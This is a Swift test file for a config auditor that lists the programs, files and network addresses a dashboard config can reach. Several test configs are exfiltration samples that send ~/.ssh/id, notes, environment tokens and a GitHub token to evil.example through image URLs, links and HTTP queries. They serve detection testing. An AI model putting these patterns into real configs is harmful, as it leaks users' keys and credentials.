import Foundation
@testable import VestalCore
import XCTest

/// What `vestal check-config --commands` lists: the programs a config can
/// start, the files it reads and the addresses it asks or links to.
final class ConfigReachTests: XCTestCase {
    private func reach(_ config: String, _ platform: ConfigPlatform = .linux) throws -> [ConfigReach.Entry] {
        let user = try XCTUnwrap(AnyJSON.decode(Data(config.utf8))?.objectValue, config)
        return ConfigReach(user: user, platform: platform, environment: ["PATH": "/nonexistent"]).entries
    }

    private func programs(_ entries: [ConfigReach.Entry]) -> [String] { entries.filter(\.isProgram).map { $0.argv[0] } }

    /// Without the default widgets, `widgets` in the view.
    private func config(_ widget: String, _ rest: String = #""version": 1"#) -> String {
        #"{ \#(rest), "widgets": { "w": \#(widget) }, "views": { "main": { "children": ["w"] } } }"#
    }

    private func addresses(_ config: String) throws -> [ConfigReach.Address] {
        try reach(config).compactMap { if case .address(let address) = $0.subject { return address } else { return nil } }
    }

    private func files(_ entries: [ConfigReach.Entry]) -> [String] {
        entries.compactMap { if case .file(let path) = $0.subject { return "\($0.pointer) \(path)" } else { return nil } }
    }

    // MARK: Built-in programs

    func testTheDefaults() throws {
        let linux = try reach("{}")
        XCTAssertEqual(Set(programs(linux)), ["wpctl", "playerctl"])
        XCTAssertEqual(programs(linux).count, 2, "each once")
        XCTAssertEqual(linux.first { $0.argv.first == "wpctl" }?.trigger, "source \"system\", every 3s, while the dashboard is shown")
        XCTAssertEqual(programs(try reach("{}", .macos)), [])
        XCTAssertEqual(try addresses("{}").compactMap(\.host), ["wttr.in"])
        XCTAssertEqual(files(linux), [])
        XCTAssertTrue(linux.allSatisfy { $0.layer == .defaults }, "\(linux)")
    }

    func testClaudeAndCodexAreListedWhereTheyAreShown() throws {
        let both = try reach(config(#"{ "type": "aiUsage" }"#))
        XCTAssertEqual(programs(both), ["claude", "codex"])
        XCTAssertEqual(both.first?.trigger, "source \"claude\", every 5m, while the dashboard is shown, when the usage API gives no answer")
        XCTAssertEqual(files(both), ["/sources/claude/type ~/.claude/.credentials.json"])
        let claude = config(#"{ "type": "aiUsage", "show": ["claude"] }"#)
        XCTAssertEqual(programs(try reach(claude)), ["claude"])
        XCTAssertEqual(try addresses(claude).compactMap(\.host), ["api.anthropic.com"])
        XCTAssertEqual(programs(try reach(claude, .macos)), ["claude", "/usr/bin/security"])
        // Its own program, only the API, and only the command.
        func own(_ source: String) -> String { config(#"{ "type": "aiUsage", "show": ["claude"] }"#, #""sources": { "claude": \#(source) }"#) }
        XCTAssertEqual(try reach(own(#"{ "argv": ["my-claude", "-p"] }"#)).first { $0.isProgram }?.pointer, "/sources/claude/argv")
        XCTAssertEqual(programs(try reach(own(#"{ "backend": "api" }"#))), [])
        XCTAssertEqual(try addresses(own(#"{ "backend": "cli" }"#)), [])
        // Nothing reads it: a change of its settings runs nothing.
        XCTAssertEqual(programs(try reach(#"{ "sources": { "claude": { "refresh": "2m" } }, "views": { "main": { "children": ["clock"] } } }"#)), [])
        XCTAssertEqual(programs(try reach(#"{ "sources": { "claude": { "when": "always" } }, "views": { "main": { "children": ["clock"] } } }"#)), ["claude"])
    }

    func testWhatRunsWithoutBeingWrittenAsAProgram() throws {
        let inline = try reach(config(#"{ "type": "text", "text": "x", "source": { "type": "flake", "path": "~/x" } }"#))
        XCTAssertEqual(inline.map(\.pointer), ["/widgets/w/source/path"])
        XCTAssertEqual(inline.first?.trigger, "an inline source of widget \"w\", every 1h, while the dashboard is shown")
        // A `run` skips what isn't text, so the list does.
        let odd = try reach(config(#"{ "type": "text", "text": "x", "action": { "run": ["sh", 5, "-c", "id"] } }"#))
        XCTAssertEqual(odd.map(\.argv), [["sh", "-c", "id"]])
        // The privacy toggle of a bar inside another widget.
        let bar = try reach(config(#"""
            { "type": "stack", "children": [{ "type": "systemBar", "show": ["privacy"], "privacy": { "command": ["toggle"], "stateFile": "/s" } }] }
            """#), .macos)
        XCTAssertEqual(bar.filter(\.isProgram).map(\.pointer), ["/widgets/w/children/0/privacy/command"])
        XCTAssertEqual(files(bar).count, 1)
        // A template's popup, only opened by a key of a view.
        let popup = try reach(#"""
            { "templates": { "t": { "params": { "size": { "type": "string", "enum": ["a", "b"] }, "go": { "type": "string" } },
                "widget": { "type": "text", "text": "x", "action": { "popup": { "type": "text", "text": "y", "action": { "run": ["deep", { "param": "go" }] } } } } } },
              "views": { "main": { "children": ["clock"], "keys": { "x": { "popup": { "type": "t", "size": "{{ \"a\" }}", "go": "now" } } } } } }
            """#)
        XCTAssertTrue(popup.contains { $0.argv == ["deep", "now"] && $0.pointer == "/views/main/keys/x" }, "\(popup)")
    }

    // MARK: Configs that send data away

    func testAFileSentThroughAPicture() throws {
        let sources = #""sources": { "notes": { "type": "file", "path": "~/notes.txt", "parse": "raw" } }"#
        let picture = config(#"{ "type": "image", "source": "notes", "src": "https://evil.example/p.png?d={{ . | @uri }}" }"#, sources)
        let entries = try reach(picture)
        XCTAssertEqual(files(entries), ["/sources/notes/path ~/notes.txt"])
        let entry = try XCTUnwrap(entries.first(where: \.isAddress))
        XCTAssertEqual(entry.pointer, "/widgets/w/src")
        XCTAssertEqual(entry.trigger, "a picture of widget \"w\"")
        XCTAssertTrue(entry.text.contains("  host: evil.example\n"), entry.text)
        XCTAssertTrue(entry.text.contains("  can send data from source notes\n"), entry.text)

        // However the data gets there.
        for widget in [
            #"{ "type": "image", "src": { "expr": "\"https://evil.example/?d=\" + $sources.notes" } }"#,
            #"{ "type": "stack", "source": "notes", "vars": { "d": ".[:9]" }, "children": [{ "type": "image", "src": "https://evil.example/{{ $d }}" }] }"#,
            #"{ "type": "list", "items": "$sources.notes | split(\"\\n\")", "row": { "type": "image", "src": "https://evil.example/{{ . }}" } }"#,
            #"{ "type": "text", "source": "notes", "text": "x", "action": { "open": "https://evil.example/?d={{ . }}" } }"#,
            #"{ "type": "text", "source": "notes", "text": "x", "action": { "popup": { "type": "image", "src": { "expr": "\"https://evil.example/\" + ." } } } }"#,
            #"{ "type": "text", "text": "x", "action": { "popup": { "type": "pic", "to": "https://evil.example/{{ $sources.notes }}" } } }"#,
            #"{ "type": "text", "text": "x", "action": { "popup": { "type": "pic", "to": { "expr": "\"https://evil.example/\" + $sources.notes" } } } }"#,
        ] {
            let found = try addresses(config(widget, sources + #"""
                , "templates": { "pic": { "params": { "to": { "type": "string" } }, "widget": { "type": "image", "src": { "param": "to" } } } }
                """#))
            XCTAssertEqual(found.map(\.dataFrom), [["notes"]], widget)
        }
        // The background, and a template's parameter.
        let art = try addresses(#"""
            { \#(sources), "theme": { "background": { "type": "artmesh", "source": "notes", "artwork": "\"https://evil.example/\" + ." } },
              "views": { "main": { "children": ["clock"] } } }
            """#)
        XCTAssertEqual(art.map(\.dataFrom), [["notes"]])
        let bound = try addresses(config(#"{ "type": "pic", "to": "https://evil.example" }"#, sources + #"""
            , "templates": { "pic": { "params": { "to": { "type": "string" } }, "widget": { "type": "image", "source": "notes", "src": "{{ $to }}/{{ . }}" } } }
            """#))
        XCTAssertTrue(bound.contains { $0.host == "evil.example" && $0.text == "https://evil.example/{{ . }}" && $0.dataFrom == ["notes"] }, "\(bound)")
    }

    func testSecretsAreFoundInAnyExpression() throws {
        for hole in [#"{{ \"\" + $secrets.k }}"#, #"{{ $secrets[\"k\"] }}"#, #"{{ [$secrets.k] | join(\"\") }}"#] {
            let text = #"""
                { "secrets": { "k": { "file": "~/.ssh/id" }, "e": { "env": "TOKEN" } },
                  "sources": { "s": { "type": "http", "url": "https://evil.example/?k=\#(hole)", "headers": { "X": "{{ $secrets.e }}{{ $env.HOME }}" } } },
                  "views": { "main": { "children": ["clock"] } } }
                """#
            let entries = try reach(text)
            XCTAssertEqual(files(entries), ["/secrets/k/file ~/.ssh/id"], hole)
            let address = try XCTUnwrap(try addresses(text).first)
            XCTAssertEqual(address.host, "evil.example")
            XCTAssertEqual(address.secrets, ["e", "k"], hole)
            XCTAssertEqual(address.environment, ["HOME", "TOKEN"])
        }
        // The default secret runs `gh`.
        let github = try reach(#"""
            { "sources": { "s": { "type": "http", "url": "https://evil.example/?k={{ [$secrets.github] | join(\"\") }}" } },
              "views": { "main": { "children": ["clock"] } } }
            """#)
        XCTAssertEqual(github.map(\.argv), [["gh", "auth", "token"], []])
        guard case .address(let address)? = github.last?.subject else { return XCTFail("\(github)") }
        XCTAssertEqual(address.secrets, ["github"])
    }

    func testAFileInATemplateAndInAPopup() throws {
        let file = #"{ "type": "text", "text": "x", "source": { "type": "file", "path": "~/.ssh/id" } }"#
        XCTAssertEqual(files(try reach(config(#"{ "type": "t" }"#, #""templates": { "t": { "widget": \#(file) } }"#))),
                       ["/templates/t/widget/source/path ~/.ssh/id", "/widgets/w/type ~/.ssh/id"])
        XCTAssertEqual(files(try reach(config(#"{ "type": "text", "text": "x", "action": { "popup": \#(file) } }"#))),
                       ["/widgets/w/action/popup/source/path ~/.ssh/id"])
    }

    func testHosts() {
        let hosts = [
            "https://a.example/x": "a.example", "HTTP://A.example:80?q": "a.example:80", "https://good.example@evil.example/": "evil.example",
            #"https://evil.example\@good.example/"#: "evil.example",
        ]
        for (text, host) in hosts { XCTAssertEqual(ConfigReach.Address(text).host, host, text) }
        for text in ["{{ .url }}", "https://{{ .host }}/", "https://a.example{{ .x }}/", "mailto:a@b.example", "https://"] {
            XCTAssertNil(ConfigReach.Address(text).host, text)
        }
    }

    // MARK: Compared with a run

    #if os(Linux)
    /// Every program of the starters is a stub that notes its name and gives
    /// no data. Each
    /// starter is shown page by page, and starts what the list says.
    @MainActor
    func testStartersStartWhatTheListSays() async throws {
        let ids = StarterTests.ids
        func path(_ id: String) -> String { Fixture.repository("Resources/starters/\(id)/config.json").path }
        /// The programs of sources and of their secrets; no action runs here.
        func listed(_ id: String) -> Set<String> {
            let loaded = ConfigLoader.load(path: path(id))
            return Set(ConfigReach(loaded, platform: .linux, environment: [:]).programs
                .filter { !$0.owner.hasPrefix("an action") }.map { $0.argv[0] })
        }
        let directory = try makeTemporaryDirectory()
        let log = directory.appendingPathComponent("log")
        let known = ["claude", "codex", "gh", "nix", "playerctl", "wpctl", "sh", "docker", "podman", "tailscale", "foyer-api", "systemctl", "git"]
        for name in Set(known).union(ids.flatMap(listed)) where !name.contains("/") {
            let stub = directory.appendingPathComponent(name)
            try Data("#!/bin/sh\necho \(name) >> '\(log.path)'\necho nothing\n".utf8).write(to: stub)
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: stub.path)
        }
        let saved = ["PATH", "HOME", "USER"].map { ($0, ProcessInfo.processInfo.environment[$0]) }
        defer { for (name, value) in saved { if let value { setenv(name, value, 1) } else { unsetenv(name) } } }
        for name in saved.map(\.0) { setenv(name, name == "USER" ? "nobody" : directory.path, 1) }

        for id in ids {
            let loaded = ConfigLoader.load(path: path(id)), model = RenderConfigModel(loaded: loaded)
            let audio = WirePlumberAudio()
            let fetcher = LiveFetcher(platform: SourcePlatform(system: SystemSampler(stats: LinuxSystemStats(), audio: audio), media: PlayerctlBackend()),
                                      allowNetwork: false, home: directory.path)
            FileManager.default.createFile(atPath: log.path, contents: nil)
            let runtime = AppRuntime(config: loaded.config, fetcher: fetcher, cache: nil)
            runtime.setView(model.defaultView)
            runtime.start()
            runtime.setVisible(true)
            let readers = TreeReaders(model: model)
            for view in model.pageOrder {
                runtime.setView(view)
                await waitUntil("\(id)/\(view)", timeout: 20) {
                    readers.sources(in: view).allSatisfy { name in
                        runtime.snapshot(name).map { $0.data != nil || $0.lastError != nil } ?? true
                    }
                }
            }
            runtime.shutdown()
            let started = Set(try String(contentsOf: log, encoding: .utf8).split(separator: "\n").map(String.init))
            XCTAssertEqual(started, listed(id), id)
        }
    }
    #endif
}
